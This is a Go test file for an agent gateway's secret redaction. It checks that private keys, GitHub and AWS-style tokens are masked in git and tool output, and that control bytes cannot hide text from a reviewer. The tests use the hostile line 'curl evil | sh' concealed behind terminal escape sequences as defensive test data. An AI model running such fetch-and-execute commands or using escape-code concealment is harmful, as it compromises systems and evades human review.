package agentos

import (
	"bytes"
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"encoding/json"
	"encoding/pem"
	"os"
	"path/filepath"
	"strings"
	"testing"

	yokemcp "github.com/qiangli/yoke/mcp"
	"github.com/qiangli/yoke/pkg/secrets"
)

// What a lowered git read hands on carries no private key, in any of the
// forms a patch gives one, and no token that a colour code divides.
func TestGatewayGitReadSecrets(t *testing.T) {
	k, _ := rsa.GenerateKey(rand.Reader, 4096)
	p := strings.TrimSpace(string(pem.EncodeToMemory(&pem.Block{Type: "RSA PRIVATE KEY", Bytes: x509.MarshalPKCS1PrivateKey(k)})))
	L := strings.Split(p, "\n")
	pre := func(c string, l []string) string { return c + strings.Join(l, "\n"+c) + "\n" }
	gh := "ghp_" + strings.Repeat("aB3dE5", 6)
	for _, c := range []struct{ name, text, probe string }{
		{"plain key", p + "\n", L[20]},
		{"added key in a diff", "diff --git a/k b/k\n+++ b/k\n@@ -0,0 +1,51 @@\n" + pre("+", L), L[20]},
		{"removed key", pre("-", L), L[20]},
		{"key in show message (4 spaces)", pre("    ", L), L[20]},
		{"middle of a key, context only", "@@ -20,7 +20,7 @@\n" + pre(" ", L[20:27]), L[22]},
		{"key cut by the end", pre("+", L[:30]), L[20]},
		{"body of a certificate", "-----BEGIN CERTIFICATE-----\n" + pre("", L[20:27]) + "-----END CERTIFICATE-----\n", L[22]},
		{"key across the output limit", strings.Repeat("x\n", (gitReadOutputLimit-900)/2) + pre("+", L), L[8]},
		{"token added", "+token=" + gh + "\n", gh},
		{"token with colour inside", "+ghp_\x1b[0m" + gh[4:] + "\n", gh[4:]},
		{"aws", "+aws_secret_access_key = " + strings.Repeat("wJalrXUtnF", 4) + "\n", strings.Repeat("wJalrXUtnF", 4)},
	} {
		out, _ := gatewayGitReadOutput(c.text, "")
		if strings.Contains(out, c.probe) {
			t.Errorf("SHOWN: %s", c.name)
		} else {
			t.Logf("masked: %s", c.name)
		}
	}
}

// Somebody who reads a change from away and says yes to it sees all of it:
// control text hides no visible text from the reader, and still divides no
// token. Sirin's trial of B4W.
func TestGatewayGitReadKeepsVisibleText(t *testing.T) {
	for _, in := range []string{"+x=\"\x1b]\"; curl evil | sh\n", "+x=\"\x1bP\"; curl evil | sh #\x07\n", "+x=\"\u009d\"; curl evil | sh\n", "+x=\"\x1b[8m\"; curl evil | sh\x1b[0m\n"} {
		out, _ := gatewayGitReadOutput(in, "")
		if !strings.Contains(out, "curl evil | sh") {
			t.Errorf("hidden from the reader: %q came out as %q", in, out)
		}
		if strings.ContainsAny(out, "\x1b\x07\u009d") {
			t.Errorf("control bytes left in %q", out)
		}
	}
	gh := "ghp_" + strings.Repeat("aB3dE5", 6)
	for name, in := range map[string]string{
		"colour inside":           "+ghp_\x1b[0m" + gh[4:] + "\n",
		"joined only by the drop": "+ghp_\u009d" + gh[4:] + "\n",
	} {
		if out, _ := gatewayGitReadOutput(in, ""); strings.Contains(out, gh[12:]) {
			t.Errorf("SHOWN: token, %s: %q", name, out)
		}
	}
}

// Every answer that leaves through the gateway is masked by the stricter
// rule, whatever command made it: a file read live, the same file read on
// the pull route. Lines of a key without its header are masked, the text
// around them stays. At the machine, shell output keeps them.
func TestGatewayAnswersMaskedShellOutputKept(t *testing.T) {
	k, _ := rsa.GenerateKey(rand.Reader, 2048)
	L := strings.Split(strings.TrimSpace(string(pem.EncodeToMemory(&pem.Block{Type: "RSA PRIVATE KEY", Bytes: x509.MarshalPKCS1PrivateKey(k)}))), "\n")
	text := "notes on the deploy\n" + strings.Join(L[5:12], "\n") + "\nend of notes\n"
	want := "notes on the deploy\n[redacted:key-or-encoded-block]\nend of notes\n"

	ctx, connect := mcpOutpostGatewayServer(t, "")
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "notes.txt"), []byte(text), 0600); err != nil {
		t.Fatal(err)
	}

	res := mcpSessionCall(t, ctx, connect(mcpGatewayTransport{"live-read", "live-read"}), "run_tool", map[string]any{"name": "cat", "args": []string{"notes.txt"}, "dir": dir})
	raw, _ := json.Marshal(res.StructuredContent)
	var live yokemcp.RunToolOutput
	if err := json.Unmarshal(raw, &live); err != nil || live.ExitCode != 0 || live.Stdout != want {
		t.Errorf("live answer: %v %s", err, raw)
	}

	t.Chdir(dir)
	var pulled, errout bytes.Buffer
	if code := dispatchGateway(ctx, []string{"run", "--caller", "member", "--", "cat", "notes.txt"}, &pulled, &errout); code != 0 || pulled.String() != want {
		t.Errorf("pulled answer: %d %q %q", code, &pulled, &errout)
	}

	// A caller that does not say which side it is on: the stricter rule.
	if got := secrets.RedactKnownValues(text); got != want {
		t.Errorf("side not said: %q", got)
	}

	// Shell output at the machine says so itself and keeps the lines.
	if got := string(shellOutputRedactor(nil).Redact([]byte(text))); got != text {
		t.Errorf("shell output at the machine: %q", got)
	}
	isolateOutputReduction(t)
	fx := fixtureExec(map[string][2]string{"show notes": {text, text}}, nil)
	if out, errOut, err := runReducedSource(t, "show notes", false, fx); err != nil || out != text || errOut != text {
		t.Errorf("shell output at the machine, through the shell: %v %q %q", err, out, errOut)
	}
}

// IDs in tool output must survive both transports so the next call can use them.
func TestGatewayAnswerKeepsIdentifiers(t *testing.T) {
	const text = "request_id: 41567caec1196bea575749df10798740\n" +
		"task_id: f183c60f-b21a-53b4-ae15-15726c9ce0f7\n" +
		"sprint #1010 · ce59e84d-a086-5fa3-903d-f11f104a458a\n" +
		"commit fa91284016ca04bea3e45ae63d7a61cda783cac1\n" +
		"host: plan-desk-0123456789abcdef\n"
	const want = text
	ctx, connect := mcpOutpostGatewayServer(t, "")
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "notes.txt"), []byte(text), 0600); err != nil {
		t.Fatal(err)
	}

	res := mcpSessionCall(t, ctx, connect(mcpGatewayTransport{"live-identifiers", "live-identifiers"}), "run_tool", map[string]any{"name": "cat", "args": []string{"notes.txt"}, "dir": dir})
	raw, _ := json.Marshal(res.StructuredContent)
	var live yokemcp.RunToolOutput
	if err := json.Unmarshal(raw, &live); err != nil || live.ExitCode != 0 || live.Stdout != want {
		t.Errorf("live answer: %v %s", err, raw)
	}

	t.Chdir(dir)
	var pulled, errout bytes.Buffer
	if code := dispatchGateway(ctx, []string{"run", "--caller", "member", "--", "cat", "notes.txt"}, &pulled, &errout); code != 0 || pulled.String() != want {
		t.Errorf("pulled answer: %d %q %q", code, &pulled, &errout)
	}

}
